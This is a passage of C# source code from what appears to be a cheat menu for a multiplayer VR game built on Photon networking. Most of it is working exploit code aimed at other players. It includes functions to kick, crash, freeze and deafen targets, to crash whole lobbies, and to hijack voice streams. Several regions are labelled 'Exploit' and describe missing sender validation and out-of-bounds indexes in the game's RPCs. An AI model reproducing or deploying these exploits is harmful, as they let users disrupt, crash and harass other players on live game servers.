            Vector3 targetDirection = new Vector3(-71.33718f, 101.4977f, -93.09029f) - rig.headMesh.transform.position;
            ThrowableProjectiles.SendBarrelProjectile(rig.transform.position + (rig.headMesh.transform.position - new Vector3(-71.33718f, 101.4977f, -93.09029f)).normalized * 0.1f, targetDirection.normalized * 50f, Quaternion.identity, new RaiseEventOptions { TargetActors = new[] { target.ActorNumber } });
        }

        public static void CityKickPlayer(NetPlayer target)
        {
            VRRig rig = GetVRRigFromPlayer(target);
            if (rig == null) return;
            ThrowableProjectiles.SendBarrelProjectile(rig.transform.position + (rig.transform.position - new Vector3(-71.14215f, 13.73829f, -95.17883f)).normalized * 0.1f, (new Vector3(-71.14215f, 13.73829f, -95.17883f) - rig.transform.position).normalized * 5000f, Quaternion.identity, new RaiseEventOptions { TargetActors = new[] { target.ActorNumber } });
        }

        public static void StumpKickPlayer(NetPlayer player)
        {
            if (!References.Computer.friendJoinCollider.playerIDsCurrentlyTouching.Contains(player.UserId))
            {
                Notifications.SendFormat("red", "ERROR", "The player must be in stump.");
                return;
            }

            if (!ManagerRegistry.NetworkSystem.SessionIsPrivate)
            {
                Notifications.SendFormat("red", "ERROR", "You must be in a private room.");
                return;
            }

            Coroutines.instance.StartCoroutine(StumpKickDelay(() =>
            {
                ManagerRegistry.PhotonNetworkController.shuffler = Random.Range(0, 99).ToString().PadLeft(2, '0') + Random.Range(0, 99999999).ToString().PadLeft(8, '0');
                ManagerRegistry.PhotonNetworkController.keyStr = Random.Range(0, 99999999).ToString().PadLeft(8, '0');

                NearbyFollowCommand(References.Computer.friendJoinCollider, NetPlayerToPlayer(player));
                RPCProtection();
            }, () =>
            {
                CreateKickRoom();
            }));
        }

        public static void ElevatorKickPlayer(NetPlayer player)
        {
            if (PhotonNetwork.IsMasterClient)
                SendTimedRPC(ManagerRegistry.GRElevatorManager.photonView, -750, "RemoteActivateTeleport", new RaiseEventOptions { TargetActors = new[] { player.ActorNumber } }, (int)ManagerRegistry.GRElevatorManager.currentLocation, 3, GRElevatorManager.LowestActorNumberInElevator());
            else
                ManagerRegistry.GRElevatorManager.SendRPC("RemoteElevatorButtonPress", RpcTarget.MasterClient, new[] { 3, (int)ManagerRegistry.GRElevatorManager.currentLocation });

            RPCProtection();
        }

        public static void BreakAudioPlayer(NetPlayer target)
        {
            References.MyRigView?.SendRPC("RPC_PlayHandTap", target, 111, false, 0.1f);
            RPCProtection();
        }

        public static void SetMasterClientPlayer(NetPlayer target)
        {
            if (Time.time > setMasterDelay)
            {
                PhotonNetwork.SetMasterClient(NetPlayerToPlayer(target));
                setMasterDelay = Time.time + 5f;
            }
        }

        public static void FakeKickPlayer(NetPlayer target)
        {
            VRRig rig = GetVRRigFromPlayer(target);
            if (rig == null) return;
            Coroutines.instance.StartCoroutine(FakeLeaveRoutine(rig, target));
        }

        public static void FakeCrashPlayer(NetPlayer target)
        {
            VRRig rig = GetVRRigFromPlayer(target);
            if (rig == null) return;
            Coroutines.instance.StartCoroutine(FakeCrashRoutine(rig, target));
        }

        public static void FakeFreezePlayer(NetPlayer target)
        {
            VRRig rig = GetVRRigFromPlayer(target);
            if (rig == null) return;
            Coroutines.instance.StartCoroutine(FakeFreezeRoutine(rig, target));
        }

        public static void GuardianGrabPlayer(NetPlayer target)
        {
            if (!IsGuardian(Networking.LocalPlayer))
            {
                Notifications.SendFormat("red", "ERROR", "You must be guardian.");
                return;
            }

            VRRig rig = GetVRRigFromPlayer(target);
            if (rig == null) return;
            GetNetworkViewFromVRRig(rig).SendRPC("GrabbedByPlayer", RpcTarget.Others, true, false, false);
            RPCProtection();
        }

        public static void GuardianReleasePlayer(NetPlayer target)
        {
            if (!IsGuardian(Networking.LocalPlayer))
            {
                Notifications.SendFormat("red", "ERROR", "You must be guardian.");
                return;
            }

            VRRig rig = GetVRRigFromPlayer(target);
            if (rig == null) return;
            GetNetworkViewFromVRRig(rig).SendRPC("DroppedByPlayer", RpcTarget.Others, new Vector3(0f, 0f, 0f));
            RPCProtection();
        }

        public static void GuardianFlingPlayer(NetPlayer target)
        {
            SetVelocityPlayer(target, new Vector3(0f, 19.9f, 0f));
            RPCProtection();
        }

        public static void GuardianSpazPlayer(NetPlayer target)
        {
            SetVelocityPlayer(target, RandomVector3(50f));
            RPCProtection();
        }

        public static void GuardianPhysicalFreezePlayer(NetPlayer target)
        {
            SetVelocityPlayer(target, Vector3.zero);
            RPCProtection();
        }

        public static void CrashPlayer(NetPlayer target)
        {
            VRRig rig = GetVRRigFromPlayer(target);
            if (rig == null) return;
            TryCrashTarget(rig);
        }
        #endregion

        private static float snowballOverloadDelay;

        public static void EffectOverload()
        {
            if (Time.time < snowballOverloadDelay)
                return;

            snowballOverloadDelay = Time.time + 0.05f;

            Projectile.SendProjectile(
                ThrowableProjectiles.GetPreferredProjectileEntry(),
                References.LocalRig.transform.position + Vector3.up,
                new Vector3(UnityEngine.Random.Range(-15f, 15f), UnityEngine.Random.Range(10f, 20f), UnityEngine.Random.Range(-15f, 15f))
            );
        }

        public static void SnowballSpamOff() =>
            snowballOverloadDelay = 0f;

















        public static void InstantParty()
        {
            if (Time.time > Fun.instantPartyDelay)
            {
                Fun.instantPartyDelay = Time.time + 0.1f;

                ManagerRegistry.FriendshipGroupDetection.suppressPartyCreationUntilTimestamp = 0f;
                ManagerRegistry.FriendshipGroupDetection.groupCreateAfterTimestamp = 0f;

                List<int> provisionalMembers = ManagerRegistry.FriendshipGroupDetection.playersInProvisionalGroup;

                if (provisionalMembers.Count > 0)
                {
                    Color targetColor = GTColor.RandomHSV(ManagerRegistry.FriendshipGroupDetection.braceletRandomColorHSVRanges);
                    ManagerRegistry.FriendshipGroupDetection.myBraceletColor = targetColor;

                    List<int> members = new List<int> { PhotonNetwork.LocalPlayer.ActorNumber };
                    members.AddRange(from player in PhotonNetwork.PlayerListOthers where ManagerRegistry.FriendshipGroupDetection.IsInMyGroup(player.UserId) || provisionalMembers.Contains(player.ActorNumber) select player.ActorNumber);
                    ManagerRegistry.FriendshipGroupDetection.SendPartyFormedRPC(FriendshipGroupDetection.PackColor(targetColor), members.ToArray(), false);
                    RPCProtection();
                }
            }
        }

        public static void KickToSpecificRoom()
        {
            if (Time.time < timeMenuStarted + 5f)
                return;

            PromptText("What would you like the room code to be?", () => Overpowered.specificRoom = keyboardInput.ToUpper(), () => Manager.Toggle("Kick to Specific Room"), "Done", "Cancel");
        }
        public static void VoiceHijackGun()
        {
            iiMenu.Modules.Classes.GunLibrary.Target(lockTarget =>
            {
                ManagerRegistry.NetworkSystem.VoiceConnection.PrimaryRecorder.UserData = lockTarget.GetPhotonView().ViewID;
                ManagerRegistry.NetworkSystem.VoiceConnection.PrimaryRecorder.RestartRecording(true);
            }, new iiMenu.Modules.Classes.GunLibrary.GunSettings { locks = true });
        }
        public static void DisableVoiceHijack()
        {
            ManagerRegistry.NetworkSystem.VoiceConnection.PrimaryRecorder.UserData = null;
            ManagerRegistry.NetworkSystem.VoiceConnection.PrimaryRecorder.RestartRecording(true);
        }
        public static IEnumerator RopeEnableRig()
        {
            yield return new WaitForSeconds(0.3f);
            References.LocalRig.enabled = true;
        }

        private static readonly Vector3 oblivionPosition = new Vector3(99999f, 99999f, 99999f);
        private static readonly HashSet<NetPlayer> fakeLeftPlayers = new HashSet<NetPlayer>();

        private static void MuteLocally(NetPlayer player)
        {
            foreach (var line in GorillaScoreboardTotalUpdater.allScoreboardLines.Where(line => line.linePlayer == player))
            {
                line.muteButton.isOn = true;
                line.PressButton(true, GorillaPlayerLineButton.ButtonType.Mute);
            }
        }

        private static void HideFromLeaderboardLocally(NetPlayer player)
        {
            foreach (var line in GorillaScoreboardTotalUpdater.allScoreboardLines.Where(line => line.linePlayer == player))
                line.playerNameVisible = "";
        }

        private static IEnumerator FakeLeaveRoutine(VRRig rig, NetPlayer player)
        {
            yield return new WaitForSeconds(UnityEngine.Random.Range(0.2f, 0.3f));

            Notifications.SendFormat("red", "LEAVE", $"Name: {player.NickName}");
            fakeLeftPlayers.Add(player);
            MuteLocally(player);

            while (Players.ActiveRigs.Contains(rig))
            {
                HideFromLeaderboardLocally(player);
                rig.transform.position = oblivionPosition;
                yield return null;
            }

            fakeLeftPlayers.Remove(player);
        }

        private static float fakeGunDelay;
        public static void FakeKickGun()
        {
            GunLibrary.Target((gunTarget) =>
            {
                if (Time.time < fakeGunDelay)
                    return;
                fakeGunDelay = Time.time + 0.5f;

                Coroutines.instance.StartCoroutine(FakeLeaveRoutine(gunTarget, GetPlayerFromVRRig(gunTarget)));
            });
        }

        public static void FakeKickAll()
        {
            foreach (VRRig rig in Players.ActiveRigs.Where(rig => !rig.isLocal).ToList())
                Coroutines.instance.StartCoroutine(FakeLeaveRoutine(rig, GetPlayerFromVRRig(rig)));
        }

        private static IEnumerator FakeCrashRoutine(VRRig rig, NetPlayer player)
        {
            RigSerialization.skippedRigs.Add(rig);

            yield return new WaitForSeconds(0.5f);
            MuteLocally(player);

            yield return new WaitForSeconds(15f);

            yield return FakeLeaveRoutine(rig, player);
            RigSerialization.skippedRigs.Remove(rig);
        }

        public static void FakeCrashGun()
        {
            GunLibrary.Target((gunTarget) =>
            {
                if (Time.time < fakeGunDelay)
                    return;
                fakeGunDelay = Time.time + 0.5f;

                Coroutines.instance.StartCoroutine(FakeCrashRoutine(gunTarget, GetPlayerFromVRRig(gunTarget)));
            });
        }

        public static void FakeCrashAll()
        {
            foreach (VRRig rig in Players.ActiveRigs.Where(rig => !rig.isLocal).ToList())
                Coroutines.instance.StartCoroutine(FakeCrashRoutine(rig, GetPlayerFromVRRig(rig)));
        }

        private static IEnumerator FakeFreezeRoutine(VRRig rig, NetPlayer player)
        {
            RigSerialization.skippedRigs.Add(rig);

            yield return new WaitForSeconds(0.5f);
            MuteLocally(player);
        }

        public static void FakeFreezeGun()
        {
            GunLibrary.Target((gunTarget) =>
            {
                if (Time.time < fakeGunDelay)
                    return;
                fakeGunDelay = Time.time + 0.5f;

                Coroutines.instance.StartCoroutine(FakeFreezeRoutine(gunTarget, GetPlayerFromVRRig(gunTarget)));
            });
        }

        public static void FakeFreezeAll()
        {
            foreach (VRRig rig in Players.ActiveRigs.Where(rig => !rig.isLocal).ToList())
                Coroutines.instance.StartCoroutine(FakeFreezeRoutine(rig, GetPlayerFromVRRig(rig)));
        }

        public static void DisableFakeFreeze() =>
            RigSerialization.skippedRigs.Clear();

        private static bool crittersRepeatActive;
        private static float crashGunDelay;

        public static void CrittersFreeze()
        {
            if (!Networking.InRoom)
            {
                Notifications.SendFormat("red", "ERROR", "You are not in a room.", 4000);
                return;
            }
            if (crittersRepeatActive) return;

            CrittersManager instance = ManagerRegistry.CrittersManager;
            if (instance == null || instance.guard == null)
            {
                Notifications.SendFormat("yellow", "CRITTERS", "This map has no critters.", 4000);
                return;
            }
            if (instance.guard.currentOwner == null || instance.guard.currentOwner.IsLocal)
            {
                Notifications.SendFormat("yellow", "CRITTERS", "You already own the critters.", 4000);
                return;
            }

            crittersRepeatActive = true;
            Notifications.SendFormat("green", "CRITTERS", "Freezing " + instance.guard.currentOwner.NickName + "...", 3000);
            Coroutines.instance.StartCoroutine(CrittersFreezeRoutine());
        }

        private static IEnumerator CrittersFreezeRoutine()
        {
            int hits = 0;
            float end = Time.time + 30f;
            while (crittersRepeatActive && PhotonNetwork.InRoom && Time.time < end)
            {
                CrittersManager instance = ManagerRegistry.CrittersManager;
                if (instance == null || instance.guard == null) break;

                NetPlayer owner = instance.guard.currentOwner;
                if (owner != null && !owner.IsLocal)
                {
                    if (TryFreezeCrittersAuthority(false)) hits++;
                }
                else if (owner != null && owner.IsLocal)
                    break;

                yield return new WaitForSeconds(0.15f);
            }
            crittersRepeatActive = false;
            if (hits > 0)
                Notifications.SendFormat("green", "CRITTERS", "Froze the critters owner " + hits + " times.", 3000);
            else
                Notifications.SendFormat("yellow", "CRITTERS", "Freeze stopped: no remote critters owner.", 4000);
        }

        public static void CrashLobby()
        {
            if (!Networking.InRoom || !Networking.IsMasterClient) return;
            CrittersManager instance = ManagerRegistry.CrittersManager;
            if (instance == null || instance.guard == null) return;
            CrittersActor critter = null;
            float closestDistance = float.MaxValue;
            CrittersActor[] allType = GetAllType<CrittersActor>();
            foreach (CrittersActor other in allType)
            {
                if (other && other.crittersActorType != CrittersActor.CrittersActorType.Grabber && other.parentActorId == -1)
                {
                    float distance = Vector3.Distance(other.transform.position, References.LocalRig.transform.position);
                    if (distance < closestDistance)
                    {
                        closestDistance = distance;
                        critter = other;
                    }
                }
            }
            if (critter == null) return;
            FireCrashLobby(instance, critter.actorId);
            RPCProtection();
            Coroutines.instance.StartCoroutine(CrashLobbyRoutine(critter.actorId));
        }

        private static int FireCrashLobby(CrittersManager manager, int actorId)
        {
            int num = 0;
            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (rig && !rig.IsLocal())
                {
                    NetPlayer player = GetPlayerFromVRRig(rig);
                    if (player != null && !player.IsLocal)
                    {
                        manager.guard.TransferOwnership(player);
                        manager.SendRPC("RemoteCrittersActorGrabbedby", player, actorId, actorId, Quaternion.identity, Vector3.zero, false);
                        manager.SendRPC("RemoteCritterActorReleased", player, actorId, false, Quaternion.identity, Vector3.zero, Vector3.zero, Vector3.zero);
                        num++;
                    }
                }
            }
            return num;
        }

        private static IEnumerator CrashLobbyRoutine(int actorId)
        {
            yield return new WaitForSeconds(0.35f);
            if (PhotonNetwork.InRoom && Networking.IsMasterClient)
            {
                CrittersManager manager = ManagerRegistry.CrittersManager;
                if (manager != null && manager.guard != null)
                {
                    FireCrashLobby(manager, actorId);
                    RPCProtection();
                }
            }
        }

        public static void CrashGun()
        {
            GunLibrary.Aim(GunData =>
            {
                RaycastHit Ray = GunData.Ray;

                if (gunLocked && lockTarget != null && Time.time > crashGunDelay)
                {
                    crashGunDelay = Time.time + 0.4f;
                    TryCrashTarget(lockTarget);
                }
                if (GetGunInput(true))
                {
                    VRRig gunTarget = Ray.collider?.GetComponentInParent<VRRig>();
                    if (gunTarget && !gunTarget.IsLocal() && gunTarget != lockTarget)
                    {
                        gunLocked = true;
                        lockTarget = gunTarget;
                    }
                }
            }, new GunLibrary.GunSettings
            {
                onIdle = () =>
                {
                    if (gunLocked)
                        gunLocked = false;
                }
            });
        }

        private static void TryCrashTarget(VRRig target)
        {
            if (!Networking.IsMasterClient) return;
            CrittersManager instance = ManagerRegistry.CrittersManager;
            if (instance == null || instance.guard == null) return;
            NetPlayer player = GetPlayerFromVRRig(target);
            if (player == null || player.IsLocal) return;
            CrittersActor critter = null;
            float closestDistance = float.MaxValue;
            CrittersActor[] allType = GetAllType<CrittersActor>();
            foreach (CrittersActor other in allType)
            {
                if (other && other.crittersActorType != CrittersActor.CrittersActorType.Grabber && other.parentActorId == -1)
                {
                    float distance = Vector3.Distance(other.transform.position, target.transform.position);
                    if (distance < closestDistance)
                    {
                        closestDistance = distance;
                        critter = other;
                    }
                }
            }
            if (critter == null) return;
            instance.guard.TransferOwnership(player);
            instance.SendRPC("RemoteCrittersActorGrabbedby", player, critter.actorId, critter.actorId, Quaternion.identity, Vector3.zero, false);
            instance.SendRPC("RemoteCritterActorReleased", player, critter.actorId, false, Quaternion.identity, Vector3.zero, Vector3.zero, Vector3.zero);
            RPCProtection();
        }

        private static bool TryFreezeCrittersAuthority(bool notify)
        {
            CrittersManager instance = ManagerRegistry.CrittersManager;
            if (instance == null || instance.guard == null) return false;
            NetPlayer currentOwner = instance.guard.currentOwner;
            if (currentOwner == null || currentOwner.IsLocal) return false;

            CrittersActor[] allType = GetAllType<CrittersActor>();
            CrittersActor critter = null;
            CrittersActor other = null;
            int otherId = 0;
            CrittersActor fallback = null;
            float closestDistance = float.MaxValue;
            foreach (CrittersActor first in allType)
            {
                if (!first || first.crittersActorType == CrittersActor.CrittersActorType.Grabber || first.parentActorId != -1) continue;
                fallback ??= first;
                foreach (CrittersActor second in allType)
                {
                    if (second != first && second && second.crittersActorType != CrittersActor.CrittersActorType.Grabber && second.parentActorId == -1)
                    {
                        float distance = Vector3.Distance(first.transform.position, second.transform.position);
                        if (distance < closestDistance)
                        {
                            closestDistance = distance;
                            critter = first;
                            other = second;
                            otherId = second.actorId;
                        }
                    }
                }
            }

            if (critter == null)
            {
                if (fallback == null || allType == null) return false;
                CrittersGrabber localGrabber = GetAllType<CrittersGrabber>().FirstOrDefault(grabber => grabber != null && grabber.isLeft && grabber.rigPlayerId == PhotonNetwork.LocalPlayer.ActorNumber);
                if (localGrabber == null) return false;
                critter = fallback;
                otherId = localGrabber.actorId;
            }

            instance.SendRPC("RemoteCrittersActorGrabbedby", currentOwner, critter.actorId, otherId, Quaternion.identity, Vector3.zero, false);
            if (other != null)
                instance.SendRPC("RemoteCrittersActorGrabbedby", currentOwner, other.actorId, critter.actorId, Quaternion.identity, Vector3.zero, false);
            instance.SendRPC("RemoteCritterActorReleased", currentOwner, critter.actorId, false, Quaternion.identity, Vector3.zero, Vector3.zero, Vector3.zero);
            if (other != null)
                instance.SendRPC("RemoteCritterActorReleased", currentOwner, other.actorId, false, Quaternion.identity, Vector3.zero, Vector3.zero, Vector3.zero);
            RPCProtection();
            return true;
        }
        #endregion

        #region Exploit: Tag State Corruption (RPC_ReportTag pre-validation SetTaggedBy)

        private static float tagStateDelay;

        /// <summary>
        /// RPC_ReportTag calls taggedRig.SetTaggedBy(taggingRig) on the
        /// master client before any tag validation (mode, distance,
        /// cooldown) runs. Distance-fail only reports; the taggedById
        /// write on the master's rig copy has already happened.
        /// Works from any client; master's copy of the target rig now
        /// believes you tagged them last.
        /// </summary>
        private static void SendTagState(VRRig target)
        {
            if (!Networking.InRoom || target == null)
                return;

            GameModeSerializer handler = GameMode.ActiveNetworkHandler;
            if (handler == null)
                return;

            // Payload is the tagged player's actor number; info.Sender
            // (us) becomes the tagging player in SetTaggedBy. bool
            // overload targets others; master receives the report.
            handler.SendRPC("RPC_ReportTag", false, target.GetPlayer().ActorNumber);
            iiMenu.Core.Security.RPCProtection();
        }

        public static void TagStateGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                if (!GetGunInput(true) || Time.time < tagStateDelay) return;
                tagStateDelay = Time.time + 0.25f;
                SendTagState(gunTarget);
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void TagStateAll()
        {
            if (!Networking.InRoom || Time.time < tagStateDelay) return;
            tagStateDelay = Time.time + 0.5f;

            foreach (VRRig rig in Players.ActiveRigs.Where(r => !r.IsLocal()))
                SendTagState(rig);
        }

        #endregion

        #region Exploit: Ghost Lab Entrance Doors (RemoteEntranceDoorState no sender check)

        private static float ghostLabDoorDelay;
        private static bool ghostLabDoorOpenState = true;

        private static GhostLabReliableState GetGhostLabState() =>
            GetAllType<GhostLabReliableState>().FirstOrDefault();

        /// <summary>
        /// RemoteEntranceDoorState only gates on the receiving view's
        /// IsMine; there is no sender validation. The owner applies the
        /// state and re-serializes it to the whole room.
        /// </summary>
        public static void GhostLabDoors(bool open)
        {
            if (!Networking.InRoom || Time.time < ghostLabDoorDelay) return;

            GhostLabReliableState state = GetGhostLabState();
            if (state == null) return;

            ghostLabDoorDelay = Time.time + 0.1f;
            state.SendRPC("RemoteEntranceDoorState", RpcTarget.All,
                open ? GhostLab.EntranceDoorsState.OuterDoorOpen : GhostLab.EntranceDoorsState.BothClosed);
            iiMenu.Core.Security.RPCProtection();
        }

        public static void GhostLabDoorsOpen() => GhostLabDoors(true);
        public static void GhostLabDoorsClose() => GhostLabDoors(false);

        public static void GhostLabDoorsSpam()
        {
            if (!Networking.InRoom || Time.time < ghostLabDoorDelay) return;

            GhostLabReliableState state = GetGhostLabState();
            if (state == null) return;

            ghostLabDoorDelay = Time.time + 0.05f;
            ghostLabDoorOpenState = !ghostLabDoorOpenState;
            state.SendRPC("RemoteEntranceDoorState", RpcTarget.All,
                ghostLabDoorOpenState ? GhostLab.EntranceDoorsState.InnerDoorOpen : GhostLab.EntranceDoorsState.OuterDoorOpen);
            iiMenu.Core.Security.RPCProtection();
        }

        #endregion

        #region Exploit: Ghost Lab Door Crash (RemoteSingleDoorState negative index)

        private static float ghostLabCrashDelay;

        /// <summary>
        /// RemoteSingleDoorState checks doorIndex &lt; singleDoorCount but
        /// never checks &gt;= 0. A negative index throws
        /// IndexOutOfRangeException on the owning client every frame it
        /// is processed. Spam targets every client that owns a state view.
        /// </summary>
        public static void GhostLabDoorCrashAll()
        {
            if (!Networking.InRoom || Time.time < ghostLabCrashDelay) return;

            GhostLabReliableState[] states = GetAllType<GhostLabReliableState>();
            if (states == null || states.Length == 0) return;

            ghostLabCrashDelay = Time.time + 0.05f;
            foreach (GhostLabReliableState state in states)
                state.SendRPC("RemoteSingleDoorState", RpcTarget.Others, -1);

            iiMenu.Core.Security.RPCProtection();
        }

        public static void GhostLabDoorCrashGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                if (!GetGunInput(true) || Time.time < ghostLabCrashDelay) return;
                ghostLabCrashDelay = Time.time + 0.05f;

                NetPlayer targetPlayer = gunTarget.GetPlayer();
                GhostLabReliableState[] states = GetAllType<GhostLabReliableState>();
                foreach (GhostLabReliableState state in states)
                    state.SendRPC("RemoteSingleDoorState", targetPlayer, -1);

                iiMenu.Core.Security.RPCProtection();
            }, new GunLibrary.GunSettings { locks = true });
        }

        #endregion

        #region Exploit: Global Door Control (ChangeDoorState no sender check)

        private static float doorControlDelay;
        private static bool doorControlOpen = true;

        /// <summary>
        /// GTDoor.ChangeDoorState has no sender validation at all. Any client
        /// can send it on any door's PhotonView to open or close every door in
        /// the map for the whole room.
        /// </summary>
        public static void DoorsAll(bool open)
        {
            if (!Networking.InRoom || Time.time < doorControlDelay) return;

            GTDoor[] doors = GetAllType<GTDoor>();
            if (doors == null || doors.Length == 0) return;

            doorControlDelay = Time.time + 0.1f;
            GTDoor.DoorState state = open ? GTDoor.DoorState.Opening : GTDoor.DoorState.Closing;
            foreach (GTDoor door in doors)
            {
                if (door == null || door.photonView == null) continue;
                door.photonView.RPC("ChangeDoorState", RpcTarget.AllViaServer, state);
            }

            iiMenu.Core.Security.RPCProtection();
        }

        public static void DoorsOpenAll() => DoorsAll(true);
        public static void DoorsCloseAll() => DoorsAll(false);

        public static void DoorsSpam()
        {
            if (!Networking.InRoom || Time.time < doorControlDelay) return;

            GTDoor[] doors = GetAllType<GTDoor>();
            if (doors == null || doors.Length == 0) return;

            doorControlDelay = Time.time + 0.05f;
            doorControlOpen = !doorControlOpen;
            GTDoor.DoorState state = doorControlOpen ? GTDoor.DoorState.Opening : GTDoor.DoorState.Closing;
            foreach (GTDoor door in doors)
            {
                if (door == null || door.photonView == null) continue;
                door.photonView.RPC("ChangeDoorState", RpcTarget.AllViaServer, state);
            }

            iiMenu.Core.Security.RPCProtection();
        }

        #endregion

        #region Exploit: Whack-a-Mole (WhackAMoleButtonPressed no permission check)

        private static float whackAMoleDelay;

        /// <summary>
        /// WhackAMoleButtonPressed is RpcTarget.All with no sender
        /// permission check in the handler beyond a spam guard. Any
        /// client can start the game for the entire room.
        /// </summary>
        public static void WhackAMoleAll()
        {
            if (!Networking.InRoom || Time.time < whackAMoleDelay) return;

            WhackAMole[] moles = GetAllType<WhackAMole>();
            if (moles == null || moles.Length == 0) return;

            whackAMoleDelay = Time.time + 0.25f;
            foreach (WhackAMole mole in moles)
                mole.GetView.RPC("WhackAMoleButtonPressed", RpcTarget.All);

            iiMenu.Core.Security.RPCProtection();
        }

        public static void WhackAMoleGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                if (!GetGunInput(true) || Time.time < whackAMoleDelay) return;
                whackAMoleDelay = Time.time + 0.25f;

                NetPlayer targetPlayer = gunTarget.GetPlayer();
                WhackAMole[] moles = GetAllType<WhackAMole>();
                foreach (WhackAMole mole in moles)
                    mole.GetView.RPC("WhackAMoleButtonPressed", targetPlayer.GetPlayerRef());

                iiMenu.Core.Security.RPCProtection();
            }, new GunLibrary.GunSettings { locks = true });
        }

        #endregion

        #region Exploit: Cauldron Ingredients (OnIngredientAdd sender-rig-only check)

        private static float cauldronDelay;

        /// <summary>
        /// OnIngredientAdd only verifies the sender has a rig in cache;
        /// every receiver plays the ingredient FX for the index. Fire
        /// arbitrary ingredient adds on everyone's cauldron.
        /// </summary>
        public static void CauldronAll()
        {
            if (!Networking.InRoom || Time.time < cauldronDelay) return;

            MagicCauldron[] cauldrons = GetAllType<MagicCauldron>();
            if (cauldrons == null || cauldrons.Length == 0) return;

            cauldronDelay = Time.time + 0.1f;
            int index = UnityEngine.Random.Range(0, 8);
            foreach (MagicCauldron cauldron in cauldrons)
                cauldron.SendRPC("OnIngredientAdd", RpcTarget.All, index);

            iiMenu.Core.Security.RPCProtection();
        }

        public static void CauldronGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                if (!GetGunInput(true) || Time.time < cauldronDelay) return;
                cauldronDelay = Time.time + 0.1f;

                NetPlayer targetPlayer = gunTarget.GetPlayer();
                MagicCauldron[] cauldrons = GetAllType<MagicCauldron>();
                foreach (MagicCauldron cauldron in cauldrons)
                    cauldron.SendRPC("OnIngredientAdd", targetPlayer, UnityEngine.Random.Range(0, 8));

                iiMenu.Core.Security.RPCProtection();
            }, new GunLibrary.GunSettings { locks = true });
        }

        #endregion

        #region Exploit: Skeleton Jumpscare (RemoteActivateGhost IsMine-only gate)

        private static float skeletonScareDelay;

        /// <summary>
        /// RemoteActivateGhost runs on the view owner with zero sender
        /// validation. Triggers the second-look ghost scare sequence on
        /// every owner in the room.
        /// </summary>
        public static void SkeletonScareAll()
        {
            if (!Networking.InRoom || Time.time < skeletonScareDelay) return;

            SecondLookSkeletonSynchValues[] skeletons = GetAllType<SecondLookSkeletonSynchValues>();
            if (skeletons == null || skeletons.Length == 0) return;

            skeletonScareDelay = Time.time + 0.5f;
            foreach (SecondLookSkeletonSynchValues skeleton in skeletons)
            {
                skeleton.SendRPC("RemoteActivateGhost", RpcTarget.Others);
                skeleton.SendRPC("RemotePlayerSeen", RpcTarget.Others);
            }

            iiMenu.Core.Security.RPCProtection();
        }

        public static void SkeletonScareGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                if (!GetGunInput(true) || Time.time < skeletonScareDelay) return;
                skeletonScareDelay = Time.time + 0.5f;

                NetPlayer targetPlayer = gunTarget.GetPlayer();
                SecondLookSkeletonSynchValues[] skeletons = GetAllType<SecondLookSkeletonSynchValues>();
                foreach (SecondLookSkeletonSynchValues skeleton in skeletons)
                {
                    skeleton.SendRPC("RemoteActivateGhost", targetPlayer);
                    skeleton.SendRPC("RemotePlayerSeen", targetPlayer);
                }

                iiMenu.Core.Security.RPCProtection();
            }, new GunLibrary.GunSettings { locks = true });
        }

        #endregion

        #region Exploit: Party Merge Pollution (NotifyPartyMerging any-sender int[] write)

        private static float partyMergeDelay;

        /// <summary>
        /// NotifyPartyMerging lets any sender write an int[10] of actor
        /// numbers into partyMergeIDs on every receiver, keyed by the
        /// sender's actor number. Junk data degrades party grouping.
        /// </summary>
        public static void PartyMergeAll()
        {
            if (!Networking.InRoom || Time.time < partyMergeDelay) return;

            FriendshipGroupDetection detector = GetAllType<FriendshipGroupDetection>().FirstOrDefault();
            if (detector == null) return;

            partyMergeDelay = Time.time + 0.25f;
            int[] junk = Enumerable.Range(1, 10).ToArray();
            foreach (Player player in PhotonNetwork.PlayerList.Where(p => !p.IsLocal))
                detector.photonView.RPC("NotifyPartyMerging", player, junk);

            iiMenu.Core.Security.RPCProtection();
        }

        #endregion
        #region Deafen

        private static readonly byte[] Evil = new byte[] { 4, 0, 0 };
        private static float _deafenGunNext;
        private static float _deafenAllNext;

        private static int SendDeafen(LoadBalancingTransport client, int[] voiceActors, int events)
        {
            if (events < 1) return 0;
            var raise = new RaiseEventOptions { TargetActors = voiceActors };
            var send = new SendOptions { Reliability = false };

            int sent = 0;
            for (int i = 0; i < events; i++)
                if (client.LoadBalancingPeer.OpRaiseEvent(203, Evil, raise, send))
                    sent++;

            try { client.LoadBalancingPeer.SendOutgoingCommands(); } catch { }
            return sent;
        }

        public static void DeafenAll()
        {
            if (!PhotonNetwork.InRoom) return;
            if (Time.unscaledTime < _deafenAllNext) return;

            PhotonVoiceNetwork voice = PhotonVoiceNetwork.Instance;
            if (voice?.Client?.CurrentRoom == null) return;

            _deafenAllNext = Time.unscaledTime + 2f;
            int me = voice.Client.LocalPlayer?.ActorNumber ?? -1;
            List<int> targets = new List<int>();
            foreach (Player p in voice.Client.CurrentRoom.Players.Values)
                if (p != null && p.ActorNumber != me) targets.Add(p.ActorNumber);

            if (targets.Count == 0) return;
            SendDeafen(voice.Client, targets.ToArray(), 3);
        }

        public static void DeafenGun()
        {
            GunLibrary.Aim(gunData =>
            {
                RaycastHit ray = gunData.Ray;

                if (GunLibrary.gunLocked && GunLibrary.lockTarget != null && Time.unscaledTime >= _deafenGunNext)
                {
                    int va = VoiceCrash.MainToVoiceActor(GunLibrary.lockTarget.GetPlayer().ActorNumber);
                    if (va > 0)
                    {
                        PhotonVoiceNetwork voice = PhotonVoiceNetwork.Instance;
                        if (voice?.Client != null)
                        {
                            _deafenGunNext = Time.unscaledTime + 2f;
                            SendDeafen(voice.Client, new[] { va }, 3);
                        }
                    }
                }

                if (GunLibrary.GetGunInput(true))
                {
                    VRRig gunTarget = ray.collider.GetComponentInParent<VRRig>();
                    if (gunTarget && !gunTarget.IsLocal())
                    {
                        GunLibrary.gunLocked = true;
                        GunLibrary.lockTarget = gunTarget;
                    }
                }
            }, new GunLibrary.GunSettings
            {
                onIdle = () =>
                {
                    if (GunLibrary.gunLocked)
                    {
                        GunLibrary.gunLocked = false;
                        References.LocalRig.enabled = true;
                    }
                }
            });
        }

        #endregion

        #region Steam Crash / Voice Lag


        public enum WiretapCrashMode { Highest, Lowest, All }

